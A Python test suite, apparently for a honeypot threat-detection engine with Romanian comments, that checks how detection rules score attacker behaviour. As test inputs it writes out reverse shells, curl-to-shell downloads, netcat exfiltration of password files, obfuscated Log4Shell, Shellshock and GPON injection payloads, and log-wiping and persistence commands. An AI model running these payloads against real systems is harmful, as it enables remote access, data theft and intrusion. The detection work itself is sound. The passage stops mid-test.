# Ruleaza din folderul threat-engine:  python test_filters.py
# Fiecare test verifica o regula. Daca ceva s-a stricat, vezi exact care.

import base64
import json
import os
import random
import re
import sqlite3
import tempfile
from collections import Counter
from datetime import datetime, timedelta, timezone

from filters import (check_event, command_words, is_internal, build_alert, alert_view, describe,
                     BruteForceTracker, HONEYTOKENS, COMMAND_PATTERNS, COMMAND_WORDS, HTTP_RULES,
                     HEADER_RULES, COMMAND_NAMES, command_names, reveal, unobfuscate, SPRAY_IPS)
from events import validate_event
from engine import Engine
import storage as storage_module
from storage import SqliteStorage, SCHEMA_VERSION
import rebuild_db
from reader import read_events
from scoring import score_to_severity, session_score, worst_session
from sessions import group_sessions, session_summary, add_events, STAGES
from recommendations import DEFAULT_RECOMMENDATION
from profiles import attacker_profile
from correlation import correlate, jaccard, gather_indicators, UnionFind
from clustering import cluster, behavior_signature, MIN_IPS
from blocklist import format_blocklist
from filters import check_persistence, expand_variables, MAX_GROWTH
from sessions import COUNT_LIMIT, is_download
from attack_techniques import technique_for, navigator_layer
from texts import (RULE_LABELS, REASON_TEMPLATES, TAG_LABELS, CAMPAIGN_REASONS, FAMILY_LABELS, present_stages,
                   present_campaign, present_family, present_incident)
from recommendations import recommend
from fingerprint import normalize, script_hash
from classification import classify, known_scanner
from incidents import incidents
from reports import file_kind, compare_nodes, downloads_by_kind
from metrics import metrics_text
from tags import event_tags, password_tags

HERE = os.path.dirname(os.path.abspath(__file__))


def command(text, url=""):
    return {"event_type": "command_exec", "source_ip": "1.2.3.4",
            "payload_details": {"command": text, "extracted_url": url}}


def http(path, ua=None, body=None):
    payload = {"http_path": path}
    if ua is not None:
        payload["http_user_agent"] = ua
    if body is not None:
        payload["raw_data"] = body
    return {"event_type": "http_request", "source_ip": "1.2.3.4", "payload_details": payload}


def login(user, password, success, second, ip="1.2.3.4", session="s1"):
    return {"event_type": "login_attempt", "source_ip": ip, "session_id": session,
            "timestamp": f"2026-11-17T10:00:{second:02d}.000Z",
            "credentials": {"username": user, "password": password, "success": success}}


def score(event, tracker=None):
    return check_event(event, tracker)[1]


def severity(event, tracker=None):
    return score_to_severity(check_event(event, tracker)[1])


def reason(event, tracker=None):
    """Textul alertei, asa cum il vede dashboard-ul."""
    verdict = check_event(event, tracker)
    return describe(verdict.rule, verdict.details, event)


def full(event_type="login_attempt", ip="45.155.205.233", when=None, **fields):
    """Un eveniment complet, ca de la agent (trece de validare)."""
    when = when or datetime(2026, 11, 17, 10, 0, tzinfo=timezone.utc)
    event = {"timestamp": when.strftime("%Y-%m-%dT%H:%M:%S.") + f"{when.microsecond // 1000:03d}Z",
             "node_id": "gateway", "event_type": event_type, "source_ip": ip,
             "source_port": 40000, "target_port": 22, "protocol": "SSH", "session_id": "sess-" + ip}
    event.update(fields)
    return event


def failed_login(ip, n, when):
    return full(ip=ip, when=when, credentials={"username": "root", "password": f"p{n}", "success": False})


# --- scorul: severitatea iese din puncte, nu e fixa ------------------------

def test_score_bands():
    assert score_to_severity(0) == "NONE"
    assert score_to_severity(5) == "LOW"
    assert score_to_severity(15) == "MEDIUM"
    assert score_to_severity(30) == "HIGH"
    assert score_to_severity(50) == "CRITICAL"


def test_command_words():
    assert command_words("cd /tmp; /bin/busybox wget x") == ["cd", "tmp", "busybox", "wget", "x"]


def test_id_is_a_whole_word():
    assert score(command("cat android.txt")) == 0          # "android" contine "id", dar nu e cuvant
    assert score(command("whoami && id")) == 6             # recunoscut, dar doar recunoastere = putine puncte


def test_download_is_serious():
    assert score(command("wget http://x/bot", "http://x/bot")) == 40
    assert severity(command("wget http://x/bot", "http://x/bot")) == "HIGH"


def test_mirai_probes():
    assert score(command("/bin/busybox ECCHI")) == 8
    assert score(command("echo -e '\\x6b\\x61\\x6d\\x69'")) == 10


def test_persistence_and_cleanup():
    assert severity(command("echo k >> ~/.ssh/authorized_keys")) == "CRITICAL"
    assert score(command("rm -rf /var/log/*")) == 30


def test_http_rules():
    assert severity(http("/index.php?id=1%27%20OR%20%271%27=%271")) == "HIGH"
    assert severity(http("/?x=${jndi:ldap://1.2.3.4/a}")) == "CRITICAL"
    assert score(http("/%252e%252e/etc/passwd")) == 15     # decodat de doua ori
    assert score(http("/")) == 0


def test_internal_ip():
    assert is_internal({"source_ip": "192.168.1.20"}) is True
    assert is_internal({"source_ip": "8.8.8.8"}) is False
    assert is_internal({"source_ip": None}) is False        # nu mai arunca exceptie


def test_successful_login():
    assert severity(login("root", "root", True, 0)) == "CRITICAL"


def test_brute_force_scales_with_attempts():
    tracker = BruteForceTracker()
    scores = []
    for second in range(10):
        scores.append(score(login("root", f"p{second}", False, second), tracker))
    # prima incercare pe root = 8; a 5-a declanseaza brute force = 20 + 5 = 25; restul tac
    assert scores == [8, 0, 0, 0, 25, 0, 0, 0, 0, 0]


def test_session_stages():
    events = [
        login("root", "x", False, 0),
        login("root", "root", True, 1),
        command("cd /tmp; wget http://x/bot", "http://x/bot"),
        command("echo '* * * * * /tmp/bot' | crontab -"),
    ]
    for second, event in enumerate(events):
        event["session_id"] = "s1"
        event["timestamp"] = f"2026-11-17T10:00:{second:02d}.000Z"
    summary = session_summary("s1", group_sessions(events)["s1"])
    assert summary["stages"] == ["connect", "login_attempt", "login_success", "commands", "download", "persistence"]
    assert summary["successful_login"] == "root:root"
    assert summary["passwords"] == ["x", "root"]


def test_every_rule_has_a_recommendation():
    events = [
        command("wget http://x/bot", "http://x/bot"), command("bash -i >& /dev/tcp/1.2.3.4/1 0>&1"),
        command("echo k >> ~/.ssh/authorized_keys"), command("rm -rf /var/log/*"),
        command("cat /etc/shadow"), command("chmod +x bot"), command("/bin/busybox ECCHI"),
        command("uname -a"), command("crontab -l"), command("python -c 'x'"),
        http("/?x=${jndi:ldap://a/b}"), http("/?id=1' or '1'='1"), http("/.env"), http("/../../x"),
        http("/?cmd=ls"), http("/?q=<script>"), login("root", "root", True, 0),
    ]
    for event in events:
        verdict = check_event(event)
        alert = alert_view(build_alert(event, verdict), event)
        assert alert["recommendation"] != DEFAULT_RECOMMENDATION, verdict.rule
        assert alert["severity"] == score_to_severity(verdict.score)


def test_behavior_builds_the_profile_score():
    # un bot care doar scaneaza aduna putine puncte; unul care intra + descarca + persistenta, multe
    scanner = [{"source_ip": "1.1.1.1", "severity": "LOW", "score": 6, "protocol": "HTTP"}]
    full_attack = [{"source_ip": "2.2.2.2", "severity": "CRITICAL", "score": 45, "protocol": "SSH"},
                   {"source_ip": "2.2.2.2", "severity": "HIGH", "score": 40, "protocol": "SSH"},
                   {"source_ip": "2.2.2.2", "severity": "CRITICAL", "score": 45, "protocol": "SSH"}]
    p_scan = attacker_profile("1.1.1.1", [], scanner, {"count": 1, "score": 6, "max_score": 6, "rules": []})
    p_full = attacker_profile("2.2.2.2", [], full_attack, {"count": 3, "score": 130, "max_score": 45, "rules": []})
    assert p_scan["threat_score"] == 6 and p_scan["overall_severity"] == "LOW"
    assert p_full["threat_score"] == 130 and p_full["overall_severity"] == "CRITICAL"


def test_attacker_profile_counts_all_alerts():
    # login reusit (CRITICAL), apoi 6 porturi scanate; dashboard-ul vede doar ultimele 5 alerte
    engine = Engine(SqliteStorage(":memory:", None, None), cache_seconds=0, recent_alerts=5)
    now = datetime(2026, 12, 5, 10, 0, tzinfo=timezone.utc)
    ip = "45.155.205.233"
    engine.ingest([full(ip=ip, when=now, credentials={"username": "root", "password": "root", "success": True})])
    engine.ingest([full(event_type="port_scan", ip=ip, when=now + timedelta(seconds=n), protocol="TCP_RAW",
                        target_port=1000 + n) for n in range(6)])
    profile = engine.attacker(ip)
    assert profile["total_alerts"] == 7
    assert profile["worst_severity"] == "CRITICAL"          # inainte: LOW (doar din ultimele 5)
    assert profile["threat_score"] == 45 + 6 * 2              # inainte: 5 * 2 = 10
    assert profile["recommendations"][0].startswith("Schimba parolele implicite")
    assert engine.blocklist() == [(ip, 57)]                   # acelasi scor ca in blocklist


def test_timestamp_must_fit_in_utc():
    # o data valida ca text, dar anul 0 / 10000 in UTC: salvarea ar crapa la fiecare retrimitere
    for timestamp in ("0001-01-01T00:00:00+01:00", "9999-12-31T23:30:00-01:00"):
        assert validate_event(full(timestamp=timestamp))[1] == "bad:timestamp"
    engine = Engine(SqliteStorage(":memory:", None, None), cache_seconds=0)
    result = engine.ingest([full(timestamp="0001-01-01T00:00:00+01:00"), full(ip="5.6.7.8")])
    assert result["accepted"] == 1 and result["rejected"] == 1   # lotul trece, doar evenimentul stricat e pus deoparte
    # anii mici raman in ordine in baza (strftime("%Y") pe Linux scrie "999", nu "0999")
    engine.ingest([full(ip="9.9.9.9", timestamp="0999-01-01T00:00:00Z")])
    assert ("0999-01-01T00:00:00.000Z",) in engine.storage.conn.execute("SELECT timestamp FROM events").fetchall()


def test_brute_force_counting_is_fast_and_exact():
    # acelasi numar ca numaratul vechi (toate greselile din +-10 minute), pe un sir in ordine
    rng = random.Random(5)
    tracker = BruteForceTracker()
    start = datetime(2026, 12, 5, 10, 0, tzinfo=timezone.utc)
    seen = []
    when = start
    for _ in range(3000):
        when += timedelta(seconds=rng.choice([0, 0.2, 1, 5, 30, 200]))
        seen.append(when)
        expected = sum(1 for old in seen if abs(when - old) <= tracker.window)
        assert tracker.add_failure("1.2.3.4", when) == expected
    # un eveniment mai vechi (lot intarziat) nu mai sterge greselile noi ale IP-ului
    tracker = BruteForceTracker()
    for n in range(10):
        tracker.add_failure("1.2.3.4", start + timedelta(seconds=n))
    tracker.add_failure("1.2.3.4", start - timedelta(minutes=30))
    assert tracker.add_failure("1.2.3.4", start + timedelta(seconds=11)) == 11
    # 50 de parole/s de la un IP, 10 minute: inainte ~75 s de procesor, acum sub o secunda
    tracker = BruteForceTracker()
    began = datetime.now()
    for n in range(30000):
        tracker.add_failure("1.2.3.4", start + timedelta(seconds=n / 50))
    assert (datetime.now() - began).total_seconds() < 5
    assert len(tracker.failures["1.2.3.4"]) == 30000


def test_obfuscated_log4shell():
    for text in ("${${lower:j}ndi:ldap://203.0.113.5/a}", "${${::-j}${::-n}${::-d}${::-i}:ldap://x/a}",
                 "${jn${lower:d}i:ldap://x/a}", "${j${upper:n}di:rmi://x/a}", "%24%7Bjndi:ldap://x/a%7D"):
        assert check_event(http("/?x=" + text)).rule == "web_log4shell", text
        assert check_event(http("/", ua=text)).rule == "web_log4shell", text


def test_broken_request_line():
    # o cerere pe care serverul n-a putut-o citi (spatii necodate): agentul pune linia in raw_data
    event = {"event_type": "http_request", "source_ip": "1.2.3.4", "payload_details": {
        "raw_data": "GET /cgi-bin/;cd /tmp;wget http://203.0.113.5/a.sh;sh a.sh HTTP/1.1"}}
    assert check_event(event).rule == "web_command_injection"
    assert reason(event) == ("incearca sa ruleze comenzi (wget) pe ruta: "
                             "GET /cgi-bin/;cd /tmp;wget http://203.0.113.5/a.sh;sh a.sh HTTP/1.1")
    # o cerere normala cu body ramane "in body"
    assert "(wget in body)" in reason(http("/x", body="a=`wget http://x/a`"))


def test_stats_count_everything():
    engine = Engine(SqliteStorage(":memory:", None, None), cache_seconds=0)
    now = datetime(2026, 11, 17, 10, 0, tzinfo=timezone.utc)
    engine.ingest([failed_login("1.2.3.4", 0, now), failed_login("1.2.3.4", 0, now + timedelta(seconds=1))])
    data = engine.stats_dict()
    assert data["total_events"] == 2
    assert data["top_credentials"] == [{"credentials": "root:p0", "count": 2}]
    assert data["alerts_by_protocol"] == {"SSH": 1}   # login pe cont critic, doar la prima incercare


def test_correlation_recovers_a_botnet():
    # 3 IP-uri diferite descarca de pe ACELASI server -> o singura campanie
    summaries = []
    for n in range(3):
        summaries.append({"source_ip": f"9.9.9.{n}", "downloads": ["http://evil.example/bins/m.arm7"],
                          "passwords": ["admin"]})
    # un IP fara legatura cu ceilalti
    summaries.append({"source_ip": "5.5.5.5", "downloads": ["http://alt.example/x"], "passwords": ["parola"]})
    campaigns = correlate(summaries)
    assert len(campaigns) == 1
    assert campaigns[0]["ips"] == ["9.9.9.0", "9.9.9.1", "9.9.9.2"]
    assert campaigns[0]["reason_codes"] == ["same_server"]
    assert jaccard({"a", "b"}, {"a", "b"}) == 1.0


def test_attack_technique_tagging():
    assert technique_for("brute_force")[0] == "T1110"
    assert technique_for("login_success")[0] == "T1078"
    assert technique_for("download_attempt")[0] == "T1105"
    assert technique_for("ceva necunoscut") is None
    # layer-ul pentru Navigator numara tehnicile; doua reguli cu aceeasi tehnica se aduna
    layer = navigator_layer({"login_success": 1, "honeytoken_login": 1, "regula necunoscuta": 5})
    assert layer["techniques"] == [{"techniqueID": "T1078", "score": 2, "comment": "Valid Accounts"}]


def test_clustering_groups_similar_behavior():
    # 3 boti IoT care se poarta la fel (telnet + busybox + descarcare) -> o familie (DBSCAN: minim 3 IP-uri)
    def iot(ip):
        return {"source_ip": ip, "protocol": "TELNET",
                "commands": ["/bin/busybox ECCHI", "wget http://x/m.arm7"],
                "stages": ["connect", "login_success", "commands", "download"]}
    scanner = {"source_ip": "7.7.7.7", "protocol": "HTTP", "commands": [], "stages": ["connect"]}
    bots = [iot(f"{n}.{n}.{n}.{n}") for n in range(1, MIN_IPS + 1)]
    families = cluster(bots + [scanner])
    assert len(families) == 1
    assert families[0]["ips"] == sorted(bot["source_ip"] for bot in bots)
    assert families[0]["code"] == "iot_botnet"
    assert present_family(families[0])["label"] == "botnet IoT (tip Mirai)"
    # prea putine IP-uri, fara alti vecini: zgomot, nu familie
    assert cluster(bots[:MIN_IPS - 1] + [scanner]) == []

    # Lantul: 3 boti identici X, F seamana cu X si cu E, E seamana cu F si cu G, G doar cu E.
    # Pragul vechi le lipea pe toate; acum E e margine (intra langa F, dar nu mai trage dupa el G).
    def signs(ip, *commands):
        return {"source_ip": ip, "protocol": "SSH", "stages": [], "commands": list(commands)}
    x = [signs(f"10.0.0.{n}", "wget", "curl", "tftp") for n in range(3)]   # proto:SSH + 3 comenzi
    f = signs("10.0.1.1", "wget", "curl", "chmod")                          # 3/5 cu X
    e = signs("10.0.1.2", "wget", "chmod", "uname")                         # 3/5 cu F, 2/6 cu X
    g = signs("10.0.1.3", "chmod", "uname", "whoami")                       # 3/5 cu E, 2/6 cu F
    families = cluster(x + [f, e, g])
    assert [fam["ips"] for fam in families] == [["10.0.0.0", "10.0.0.1", "10.0.0.2", "10.0.1.1", "10.0.1.2"]]
    check_dbscan(x + [f, e, g])


def http_login(path, user, password, ip="1.2.3.4", second=0):
    event = login(user, password, False, second, ip)
    event["protocol"] = "HTTP"
    event["payload_details"] = {"http_path": path}
    return event


def test_http_login_also_checks_the_path():
    # parola din URL nu mai ascunde exploit-ul din cale: se pastreaza scorul mai mare
    event = http_login("/login.cgi?user=admin;wget+http://203.0.113.5/x", "admin", "admin")
    assert score(event, BruteForceTracker()) == 30
    assert check_event(event).rule == "web_command_injection"
    assert "ruleze comenzi" in reason(event)
    assert severity(http_login("/?x=${jndi:ldap://a/b}", "admin", "x")) == "CRITICAL"
    # fara exploit in cale ramane regula de login
    assert score(http_login("/login.cgi?user=admin", "admin", "x")) == 8
    # pe SSH nu exista cale
    assert score(login("admin", "x", False, 0)) == 8


def test_command_injection_in_url():
    assert score(http("/cgi-bin/;wget%20http://203.0.113.5/x.sh")) == 30
    assert score(http("/shell?cd+/tmp;curl+-O+http://203.0.113.5/x")) == 30


def test_honeytoken_file_read():
    assert severity(command("cat /etc/hostapd.conf")) == "MEDIUM"
    assert severity(command("cd /etc/ppp; cat chap-secrets")) == "MEDIUM"   # doar numele, fara cale
    assert check_event(command("grep wpa /etc/hostapd.conf")).rule == "honeytoken_read"
    assert "fisier-momeala" in reason(command("grep wpa /etc/hostapd.conf"))
    # nu se pierde in spatele unei reguli mai slabe...
    assert score(command("uname -a; cat /etc/hostapd.conf")) == 20
    # ...dar nici nu acopera una mai grava (exfiltrare cu netcat)
    assert score(command("cat /etc/ppp/chap-secrets | nc 203.0.113.5 80")) == 30


def test_honeytoken_login_beats_brute_force():
    tracker = BruteForceTracker()
    scores = []
    for second in range(3):
        scores.append(score(login("root", f"p{second}", False, second), tracker))
    # parola Wi-Fi in mijlocul unui brute force: nu se pierde printre parolele gresite
    scores.append(score(login("root", "w7Kq2mVx9pLz", False, 3), tracker))
    scores.append(score(login("root", "p4", False, 4), tracker))
    # dar s-a numarat ca parola gresita: a 5-a greseala declanseaza brute force
    assert scores == [8, 0, 0, 50, 25]
    assert severity(login("2210417553", "x", False, 0)) == "CRITICAL"            # userul PPPoE
    assert severity(login("admin", '"Rp4tHx92kQ"', False, 0)) == "CRITICAL"      # copiat cu ghilimele
    assert severity(http_login("/login.cgi", "W7KQ2MVX9PLZ", "x")) == "NONE"    # alt text, nu e secretul
    text = reason(login("admin", "w7Kq2mVx9pLz", False, 0))
    assert "hostapd.conf" in text        # dashboard-ul o marcheaza HONEYTOKEN dupa numele fisierului


def test_honeytoken_alerts_are_tagged():
    read = command("cat /etc/hostapd.conf")
    read = alert_view(build_alert(read, check_event(read)), read)
    used = login("admin", "Rp4tHx92kQ", False, 0)
    used = alert_view(build_alert(used, check_event(used)), used)
    assert read["technique"] == "T1552.001" and used["technique"] == "T1078"
    assert read["recommendation"] != DEFAULT_RECOMMENDATION
    assert used["recommendation"] != DEFAULT_RECOMMENDATION


def test_correlation_links_honeytoken_reader_and_user():
    reader = {"source_ip": "9.9.9.1", "commands": ["cat /etc/ppp/chap-secrets"], "passwords": ["admin"]}
    user = {"source_ip": "8.8.8.2", "commands": [], "passwords": ["x"], "usernames": ["2210417553"]}
    other = {"source_ip": "7.7.7.3", "commands": ["cat /etc/hostapd.conf"], "passwords": []}
    campaigns = correlate([reader, user, other])
    assert len(campaigns) == 1
    assert campaigns[0]["ips"] == ["8.8.8.2", "9.9.9.1"]
    assert campaigns[0]["reason_codes"] == ["honeytoken_passed_on"]
    assert present_campaign(campaigns[0])["reasons"] == ["un IP a citit fisierul-momeala, altul i-a folosit secretul"]


def test_session_keeps_usernames():
    events = [login("2210417553", "x", False, 0), login("admin", "y", False, 1)]
    summary = session_summary("s1", group_sessions(events)["s1"])
    assert summary["usernames"] == ["2210417553", "admin"]


def test_honeytokens_match_the_agent():
    # aceleasi secrete ca in agent (fs.go). In containerul threat-engine fisierul Go nu exista.
    path = os.path.join(HERE, "..", "honeypot-agent", "internal", "vfs", "fs.go")
    if not os.path.exists(path):
        return
    with open(path, encoding="utf-8") as f:
        source = f.read()
    in_go = re.findall(r'(?:wifiPassphrase|pppoeUser|pppoePassword)\s*=\s*"([^"]*)"', source)
    in_python = [token[0] for token in HONEYTOKENS]
    assert sorted(in_go) == sorted(in_python), f"fs.go are {in_go}, filters.py are {in_python}"


def test_blocklist_uses_all_alerts():
    # recent_alerts=2: dashboard-ul vede doar ultimele 2 alerte, dar blocklist-ul si harta ATT&CK
    # se fac din TOATE (inainte, un IP periculos iesea din lista dupa 500 de alerte noi)
    storage = SqliteStorage(":memory:", None, None)
    engine = Engine(storage, cache_seconds=0, recent_alerts=2)
    now = datetime(2026, 11, 17, 10, 0, tzinfo=timezone.utc)
    bad, lab = "45.155.205.233", "192.168.1.50"
    root = {"username": "root", "password": "root", "success": True}
    engine.ingest([full(ip=bad, when=now, credentials=root),                                   # 45
                   full(event_type="command_exec", ip=bad, when=now,
                        payload_details={"command": "crontab /tmp/c"}),                           # 45
                   full(ip=lab, when=now, credentials=root),                                   # 45, privat
                   full(event_type="command_exec", ip="2.2.2.2", when=now,
                        payload_details={"command": "uname -a"})])                            # 6: prea putin
    engine.ingest([full(event_type="port_scan", ip=f"9.9.9.{n}", when=now, protocol="TCP_RAW")
                   for n in range(3)])                                                         # 2 fiecare

    assert all(a["source_ip"] != bad for a in engine.alerts()[1])   # iesit din ultimele alerte...
    assert engine.blocklist() == [(bad, 90), (lab, 45)]             # ...dar ramane de blocat
    assert format_blocklist(engine.blocklist()) == f"{bad}\n{lab}"
    hidden = Engine(storage, include_internal=False, cache_seconds=0)
    assert hidden.blocklist() == [(bad, 90)]                        # INCLUDE_INTERNAL=false: fara IP-ul privat

    assert engine.rule_counts() == {"login_success": 2, "cron_persistence": 1, "system_discovery": 1,
                                    "port_probe": 3}
    layer = navigator_layer(engine.rule_counts())
    assert [(t["techniqueID"], t["score"]) for t in layer["techniques"]] == [
        ("T1046", 3), ("T1078", 2), ("T1053.003", 1), ("T1082", 1)]


def test_nftables_handles_ipv6_and_empty():
    text = format_blocklist([("1.1.1.1", 90), ("2001:db8::1", 50)], "nftables")
    assert "type ipv4_addr\n    elements = { 1.1.1.1 }" in text      # un IPv6 intr-un set ipv4_addr
    assert "type ipv6_addr\n    elements = { 2001:db8::1 }" in text   # strica tot fisierul in nft
    assert "elements" not in format_blocklist([], "nftables")          # "elements = { }" e eroare in nft
    assert format_blocklist([("1.1.1.1", 90)], "fail2ban") == "fail2ban-client set sshd banip 1.1.1.1"


# --- toate regulile se verifica, ramane cea mai grava ---------------------

def test_strongest_command_rule_wins():
    # inainte castiga prima regula gasita, chiar daca era mai slaba
    assert check_event(command("chmod +x /tmp/x; crontab /tmp/c")).rule == "cron_persistence"
    assert check_event(command("cat /etc/passwd | nc 203.0.113.5 80")).rule == "netcat"
    assert check_event(command("nohup nc 203.0.113.5 4444 &")).rule == "netcat"
    shell = command("curl http://203.0.113.5/x.sh | bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
                    "http://203.0.113.5/x.sh")
    assert check_event(shell).rule == "reverse_shell" and severity(shell) == "CRITICAL"
    # la egalitate ramane prima din tabel, ca inainte
    assert check_event(command("wget http://x/bot", "http://x/bot")).rule == "download_attempt"
    assert check_event(command("echo k >> ~/.ssh/authorized_keys; crontab -l")).rule == "ssh_key_persistence"


def test_modern_command_variants():
    assert check_event(command("python3 -c 'import socket,os,pty'")).rule == "python_exec"
    assert check_event(command("echo cGF5bG9hZA== | base64 --decode | sh")).rule == "decode_payload"
    assert check_event(command("bash -i >& /dev/udp/203.0.113.5/53 0>&1")).rule == "reverse_shell"
    assert check_event(command("busybox nc 203.0.113.5 4444 -e /bin/sh")).rule == "reverse_shell"
    assert check_event(command("unset HISTFILE")).rule == "clear_history"
    assert check_event(command("cat /dev/null > /var/log/wtmp")).rule == "clear_logs"
    assert check_event(command("chmod 777 /tmp/.x")).rule == "make_executable"
    assert check_event(command("ncat 203.0.113.5 4444")).rule == "netcat"
    # spatii in plus, tab-uri, comenzi pe mai multe randuri (here-document): cautate ca una
    assert check_event(command("bash\t -i")).rule == "reverse_shell"
    assert check_event(command("cat <<EOF >> /root/.ssh/authorized_keys\nssh-rsa AAAA\nEOF")).rule \
        == "ssh_key_persistence"
    assert score(command("ssh -i key root@203.0.113.5")) == 0    # "-i" nu e reverse shell


# --- HTTP: adresa, User-Agent si body ----------------------------------------

def test_http_checks_user_agent_and_body():
    log4shell = http("/", ua="${jndi:ldap://203.0.113.5/a}")
    assert check_event(log4shell).rule == "web_log4shell" and severity(log4shell) == "CRITICAL"
    # acelasi tipar "... pe ruta: ..." ca inainte: dashboard-ul il traduce la fel
    assert reason(log4shell) == "Log4Shell (${jndi: in User-Agent) pe ruta: /"
    shellshock = http("/cgi-bin/status", ua="() { :; }; /bin/bash -c 'wget http://203.0.113.5/x'")
    assert check_event(shellshock).rule == "web_shellshock" and severity(shellshock) == "CRITICAL"
    alert = alert_view(build_alert(shellshock, check_event(shellshock)), shellshock)
    assert alert["technique"] == "T1190" and alert["recommendation"] != DEFAULT_RECOMMENDATION
    # User-Agent-ul unei unelte nu e o comanda injectata
    assert score(http("/", ua="curl/8.5.0")) == 0 and score(http("/", ua="Wget/1.21.4")) == 0

    # exploit IoT in body-ul unui POST (GPON): adresa singura nu spune nimic
    gpon = http("/GponForm/diag_Form?images/",
                body="XWebPageName=diag&diag_action=ping&dest_host=`busybox+wget+http://203.0.113.5/m+-O+->/tmp/m`")
    assert check_event(gpon).rule == "web_command_injection"
    assert reason(gpon) == "incearca sa ruleze comenzi (wget in body) pe ruta: /GponForm/diag_Form?images/"
    # gasit si in adresa, si in body: ramane adresa, cu textul de pana acum
    both = http("/cgi-bin/;wget%20http://x/a", body="wget http://x/a")
    assert reason(both) == "incearca sa ruleze comenzi (wget) pe ruta: /cgi-bin/;wget%20http://x/a"
    # o logare web: exploit-ul din body nu se pierde in spatele regulii de login
    event = http_login("/login.cgi", "admin", "x")
    event["payload_details"]["raw_data"] = "user=admin&cmd=reboot"
    assert check_event(event, BruteForceTracker()).rule == "web_command_injection"


def test_plus_is_a_space_in_urls():
    assert check_event(http("/index.php?id=1+union+select+1,2")).rule == "web_sql_injection"
    assert check_event(http("/?q=1'+or+'1'='1")).rule == "web_sql_injection"
    assert check_event(http("/?id=1%20UNION%20%20ALL%20SELECT%201")).rule == "web_sql_injection"


def test_reader_skips_bad_lines():
    with tempfile.TemporaryDirectory() as folder:
        path = os.path.join(folder, "events.jsonl")
        with open(path, "w", encoding="utf-8") as f:
            f.write('{"a": 1}\n\n# comentariu\n{stricat\n[1, 2]\n{"b": 2}\n')
        assert read_events(path) == [{"a": 1}, {"b": 2}]
        try:   # fisier lipsa: eroare, nu "0 evenimente" (main.py o afiseaza)
            read_events(os.path.join(folder, "lipsa.jsonl"))
            assert False, "trebuia sa arunce FileNotFoundError"
        except FileNotFoundError:
            pass


# --- pregatit pentru baza de date: cele 8 probleme, intr-un singur test ----

class BrokenStorage(SqliteStorage):
    """Ca un disc plin: orice salvare pica."""

    def __init__(self):
        super().__init__(":memory:", None, None)

    def save(self, events, alerts, rejected=()):
        raise OSError("disc plin")


def saved_alerts(storage):
    return [json.loads(data) for (data,) in storage.conn.execute("SELECT data FROM alerts ORDER BY rowid")]


def random_summaries(seed, count):
    """Sesiuni la intamplare: parole dintr-un dictionar mic, servere, fisiere-momeala."""
    rng = random.Random(seed)
    passwords = [f"p{n}" for n in range(12)]
    summaries = []
    for n in range(count):
        downloads = []
        if rng.random() < 0.15:
            downloads.append(f"http://srv{rng.randrange(25)}.example/x")
        if rng.random() < 0.05:
            downloads.append(f"1.2.3.4/bin{rng.randrange(10)}")          # fara server in adresa
        commands = rng.sample(["uname -a", "/bin/busybox X", "wget a", "crontab -l", "cat /etc/hostapd.conf",
                               "cat chap-secrets", "bash -i"], rng.randint(0, 3))
        usernames = ["root"] + (["2210417553"] if rng.random() < 0.03 else [])
        summaries.append({"source_ip": f"10.0.{n // 256}.{n % 256}",
                          "protocol": rng.choice(["SSH", "TELNET", "HTTP"]),
                          "passwords": rng.sample(passwords, rng.randint(1, 6)), "usernames": usernames,
                          "commands": commands, "downloads": downloads,
                          "stages": STAGES[:rng.randint(1, 5)]})
    return summaries


def groups_from_pairs(ips, linked):
    """Grupurile, comparand fiecare pereche (incet, dar sigur corect)."""
    groups = UnionFind(ips)
    for i in range(len(ips)):
        for j in range(i + 1, len(ips)):
            if linked(ips[i], ips[j]):
                groups.union(ips[i], ips[j])
    return sorted(sorted(g) for g in groups.groups().values() if len(g) >= 2)


def test_ready_for_the_database():
    now = datetime.now(timezone.utc)
    attacker = "91.240.118.172"
    attack = [failed_login(attacker, n, now + timedelta(seconds=n)) for n in range(4)]
    download = full(event_type="command_exec", when=now, payload_details={
        "command": "wget http://x/a", "extracted_url": "http://x/a", "raw_data": "x" * 5000})
    lab = full(ip="192.168.1.50", when=now, credentials={"username": "root", "password": "root", "success": True})
    storage = SqliteStorage(":memory:", None, None)
    engine = Engine(storage, include_internal=False, cache_seconds=0)

    # 2. un eveniment stricat e pus deoparte (cu motivul), restul lotului intra
    result = engine.ingest(attack + [download, lab, {**download, "source_ip": None}, "text"])
    assert result["accepted"] == 6 and result["rejected"] == 2
    assert result["rejected_reasons"] == ["missing:source_ip", "not_object"]
    assert validate_event({**download, "source_port": "22"})[1] == "bad:source_port"

    # 1. fiecare eveniment are event_id (al agentului sau din continut); un lot retrimis nu se dubleaza
    assert [len(event_id) for (event_id,) in storage.conn.execute("SELECT event_id FROM events")] == [32] * 6
    assert validate_event({**download, "event_id": "abc123"})[0]["event_id"] == "abc123"
    assert engine.ingest(attack)["duplicates"] == 4
    assert count(storage, "events") == 6 and engine.stats_dict()["total_events"] == 5

    # 3. alerta salvata are id-ul ei + event_id, fara copia evenimentului; dashboard-ul primeste tot
    saved = next(a for a in saved_alerts(storage) if a["rule"] == "download_attempt")
    assert "payload_details" not in saved and len(saved["alert_id"]) == 32
    shown = next(a for a in engine.alerts()[1] if a["alert_id"] == saved["alert_id"])
    assert shown["payload_details"]["raw_data"] == "x" * 5000
    assert shown["alert_reason"] == "incercare de descarcare: http://x/a" and shown["technique"] == "T1105"

    # 4. in date: coduri; textele (pe care le compara dashboard-ul) se fac la afisare
    assert engine.summaries()[0]["stages"][0] == "connect"
    assert present_stages({"stages": ["connect", "persistence"]})["stages"] == ["conectare", "persistenta"]
    assert present_family({"code": "web_scanner", "common_behavior": []})["label"] == "scanner web"
    for table in (COMMAND_PATTERNS, COMMAND_WORDS, COMMAND_NAMES, HTTP_RULES, HEADER_RULES):
        assert all(rule in RULE_LABELS for _, _, rule in table)
    trick = command("uname; echo brute-force fisier-momeala")      # textul atacatorului nu schimba tehnica
    assert alert_view(build_alert(trick, check_event(trick)), trick)["technique"] == "T1082"

    # 8. traficul intern e salvat si judecat, dar ascuns la citire (INCLUDE_INTERNAL=false)
    assert any(a["source_ip"] == "192.168.1.50" for a in saved_alerts(storage))
    assert all(a["source_ip"] != "192.168.1.50" for a in engine.alerts()[1])

    # 6 + 7. repornire (alt engine, aceleasi date): se reface tot, si brute force-ul nu porneste de la 0
    restarted = Engine(storage, include_internal=True, cache_seconds=0)
    restarted.load()
    assert restarted.stats_dict()["total_alerts"] == count(storage, "alerts") == 3
    assert restarted.ingest(attack)["duplicates"] == 4
    fifth = restarted.ingest([failed_login(attacker, 5, now + timedelta(seconds=5))])
